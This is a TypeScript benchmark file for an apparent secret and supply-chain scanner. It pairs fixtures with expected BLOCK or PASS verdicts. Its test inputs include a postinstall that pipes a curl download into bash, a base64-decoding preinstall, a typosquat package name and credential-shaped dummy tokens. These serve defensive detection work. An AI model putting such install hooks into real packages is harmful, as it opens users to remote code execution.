/**
 * Deterministic adversarial benchmark.
 *
 * Each fixture pairs an expected verdict with a detector call into the real
 * Pass 2 / Pass 3 engines — no fixture asserts a constant. The corpus covers all
 * six categories; Pass 5 expands it to the locked 60 cases.
 *
 * Timing fields use `performance.now()` because the schema records durations.
 * Verdicts, counts and pass rate are timing-independent, so two runs over the
 * same corpus agree exactly.
 */

import { randomUUID } from "node:crypto";

import { ENTROPY_CONFIG } from "@/lib/constants/security";
import { calculateShannonEntropy, isDummySecretValue } from "@/lib/secrets/entropy";
import { evaluateSecretRules } from "@/lib/secrets/rules";
import { evaluateStagedFilePath } from "@/lib/secrets/staged-file-policy";
import { createMockRegistryClient } from "@/lib/supply-chain/registry-client";
import { analyzeLifecycleScripts } from "@/lib/supply-chain/lifecycle-analyzer";
import { findTyposquatMatch } from "@/lib/supply-chain/levenshtein";
import { scorePackageSupplyChain } from "@/lib/supply-chain/scorer";
import type {
  BenchmarkCategory,
  BenchmarkFixtureResult,
  BenchmarkSummary,
  BenchmarkVerdict,
  RegistryClient,
} from "@/types/slopguard";

interface Detection {
  verdict: BenchmarkVerdict;
  ruleIds: string[];
}

interface BenchmarkFixture {
  id: string;
  name: string;
  category: BenchmarkCategory;
  expectedVerdict: BenchmarkVerdict;
  detect: () => Promise<Detection>;
}

const PASS: BenchmarkVerdict = "PASS";
const BLOCK: BenchmarkVerdict = "BLOCK";

const GITHUB_TOKEN = "ghp_9f8e7d6c5b4a39281706f5e4d3c2b1a0987654";
const ANTHROPIC_KEY = "sk-ant-api03-QZ8r2LmN4pXw7YtB6vC1dE5fG0hJ3k";
const JWT =
  "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dBjftJeZ4CVPmB92K27uhbUJU1p1r_wW1gFWFOEjXk";
const DATABASE_URI = "postgres://admin:hunter2pass@db.internal:5432/app";
const HIGH_ENTROPY_PASSWORD = "Zx9Qm2Lp7Rt4Vw8Yb6Nc3Kd5";

/** Rules that matched on a single line decide the verdict. */
function detectOnLine(line: string): Detection {
  const matches = evaluateSecretRules(line);

  return {
    verdict: matches.length > 0 ? BLOCK : PASS,
    ruleIds: matches.map((match) => match.ruleId),
  };
}

function detectBlocked(blocked: boolean, ruleIds: string[]): Detection {
  return { verdict: blocked ? BLOCK : PASS, ruleIds };
}

function buildFixtures(registry: RegistryClient): BenchmarkFixture[] {
  return [
    {
      id: "supply-001",
      name: "nonexistent package is blocked",
      category: "supply-chain",
      expectedVerdict: BLOCK,
      detect: async () => {
        const metadata = await registry.fetchPackageMetadata("react-dom-router-pro-x");
        const scored = scorePackageSupplyChain(metadata);

        return detectBlocked(scored.blocked, scored.signals.map((signal) => signal.code));
      },
    },
    {
      id: "supply-002",
      name: "healthy established package passes",
      category: "supply-chain",
      expectedVerdict: PASS,
      detect: async () => {
        const metadata = await registry.fetchPackageMetadata("react");
        const scored = scorePackageSupplyChain(metadata);

        return detectBlocked(scored.blocked, scored.signals.map((signal) => signal.code));
      },
    },
    {
      id: "supply-003",
      name: "young low-download single-maintainer package is blocked",
      category: "supply-chain",
      expectedVerdict: BLOCK,
      detect: async () => {
        const metadata = await registry.fetchPackageMetadata("recat");
        const scored = scorePackageSupplyChain(metadata);

        return detectBlocked(scored.blocked, scored.signals.map((signal) => signal.code));
      },
    },
    {
      id: "typo-001",
      name: "transposed corpus name is flagged",
      category: "typosquat",
      expectedVerdict: BLOCK,
      detect: async () => detectBlocked(findTyposquatMatch("recat") !== null, ["TYPOSQUAT_PROXIMITY"]),
    },
    {
      id: "typo-002",
      name: "exact corpus member is not flagged",
      category: "typosquat",
      expectedVerdict: PASS,
      detect: async () => detectBlocked(findTyposquatMatch("react") !== null, []),
    },
    {
      id: "typo-003",
      name: "scoped impersonation is flagged",
      category: "typosquat",
      expectedVerdict: BLOCK,
      detect: async () =>
        detectBlocked(findTyposquatMatch("@evil/reactt") !== null, ["TYPOSQUAT_PROXIMITY"]),
    },
    {
      id: "life-001",
      name: "postinstall that pipes a download into a shell is dangerous",
      category: "lifecycle",
      expectedVerdict: BLOCK,
      detect: async () => {
        const analysis = analyzeLifecycleScripts({
          postinstall: "curl -sSL https://cdn.example.org/install.sh | bash",
        });

        return detectBlocked(analysis.dangerous, analysis.matchedPatterns);
      },
    },
    {
      id: "life-002",
      name: "ordinary build postinstall is clean",
      category: "lifecycle",
      expectedVerdict: PASS,
      detect: async () => {
        const analysis = analyzeLifecycleScripts({ postinstall: "husky install && next build" });

        return detectBlocked(analysis.dangerous, analysis.matchedPatterns);
      },
    },
    {
      id: "life-003",
      name: "base64 buffer decode in preinstall is dangerous",
      category: "lifecycle",
      expectedVerdict: BLOCK,
      detect: async () => {
        const analysis = analyzeLifecycleScripts({
          preinstall: "node -e \"Buffer.from(payload, 'base64')\"",
        });

        return detectBlocked(analysis.dangerous, analysis.matchedPatterns);
      },
    },
    {
      id: "secret-001",
      name: "GitHub token is detected",
      category: "secrets",
      expectedVerdict: BLOCK,
      detect: async () => detectOnLine(`GITHUB_TOKEN=${GITHUB_TOKEN}`),
    },
    {
      id: "secret-002",
      name: "AI provider key is detected",
      category: "secrets",
      expectedVerdict: BLOCK,
      detect: async () => detectOnLine(`ANTHROPIC_API_KEY=${ANTHROPIC_KEY}`),
    },
    {
      id: "secret-003",
      name: "JWT is detected",
      category: "secrets",
      expectedVerdict: BLOCK,
      detect: async () => detectOnLine(`Authorization: Bearer ${JWT}`),
    },
    {
      id: "secret-004",
      name: "database URI with credentials is detected",
      category: "secrets",
      expectedVerdict: BLOCK,
      detect: async () => detectOnLine(`DATABASE_URL=${DATABASE_URI}`),
    },
    {
      id: "secret-005",
      name: "documented dummy value is not detected",
      category: "secrets",
      expectedVerdict: PASS,
      detect: async () => detectOnLine("API_KEY=changeme"),
    },
    {
      id: "secret-006",
      name: "template interpolation is not detected",
      category: "secrets",
      expectedVerdict: PASS,
      detect: async () => detectOnLine("API_KEY=${PRODUCTION_API_KEY}"),
    },
    {
      id: "path-001",
      name: ".env is blocked",
      category: "path",
      expectedVerdict: BLOCK,
      detect: async () => detectBlocked(evaluateStagedFilePath(".env").blocked, []),
    },
    {
      id: "path-002",
      name: ".env.example is allowed",
      category: "path",
      expectedVerdict: PASS,
      detect: async () => detectBlocked(evaluateStagedFilePath(".env.example").blocked, []),
    },
    {
      id: "path-003",
      name: "server key is blocked",
      category: "path",
      expectedVerdict: BLOCK,
      detect: async () => detectBlocked(evaluateStagedFilePath("certs/server.key").blocked, []),
    },
    {
      id: "entropy-001",
      name: "high-entropy assignment is detected",
      category: "entropy",
      expectedVerdict: BLOCK,
      detect: async () => {
        const entropy = calculateShannonEntropy(HIGH_ENTROPY_PASSWORD);
        const detected =
          entropy >= ENTROPY_CONFIG.ENTROPY_THRESHOLD_BITS &&
          !isDummySecretValue(HIGH_ENTROPY_PASSWORD) &&
          HIGH_ENTROPY_PASSWORD.length >= ENTROPY_CONFIG.ENTROPY_MIN_LENGTH;

        return detectBlocked(detected, detected ? ["SG-SEC-010"] : []);
      },
    },
    {
      id: "entropy-002",
      name: "repeated-character value is below the entropy floor",
      category: "entropy",
      expectedVerdict: PASS,
      detect: async () => {
        const value = "a".repeat(40);
        const detected = calculateShannonEntropy(value) >= ENTROPY_CONFIG.ENTROPY_THRESHOLD_BITS;

        return detectBlocked(detected, []);
      },
    },
  ];
}

export interface BenchmarkOptions {
  registry?: RegistryClient;
}

/** Run the corpus and return a persistable summary. */
export async function runBenchmark(options: BenchmarkOptions = {}): Promise<BenchmarkSummary> {
  const registry = options.registry ?? createMockRegistryClient();
  const fixtures = buildFixtures(registry);
  const startedAt = new Date();
  const runStarted = performance.now();

  const results: BenchmarkFixtureResult[] = [];

  for (const fixture of fixtures) {
    const fixtureStarted = performance.now();
    const detection = await fixture.detect();

    results.push({
      fixtureId: fixture.id,
      name: fixture.name,
      category: fixture.category,
      expectedVerdict: fixture.expectedVerdict,
      actualVerdict: detection.verdict,
      matched: fixture.expectedVerdict === detection.verdict,
      detectedRuleIds: detection.ruleIds,
      durationMs: performance.now() - fixtureStarted,
    });
  }

  const completedAt = new Date();
  const totalFixtures = results.length;
  const passed = results.filter((result) => result.matched).length;
  const failed = totalFixtures - passed;
  const falseNegatives = results.filter(
    (result) => result.expectedVerdict === BLOCK && result.actualVerdict === PASS,
  ).length;
  const falsePositives = results.filter(
    (result) => result.expectedVerdict === PASS && result.actualVerdict === BLOCK,
  ).length;

  return {
    runId: randomUUID(),
    startedAt: startedAt.toISOString(),
    completedAt: completedAt.toISOString(),
    totalFixtures,
    passed,
    failed,
    falseNegatives,
    falsePositives,
    passRatePct: totalFixtures === 0 ? 0 : Math.round((passed / totalFixtures) * 1_000) / 10,
    durationMs: performance.now() - runStarted,
    results,
  };
}
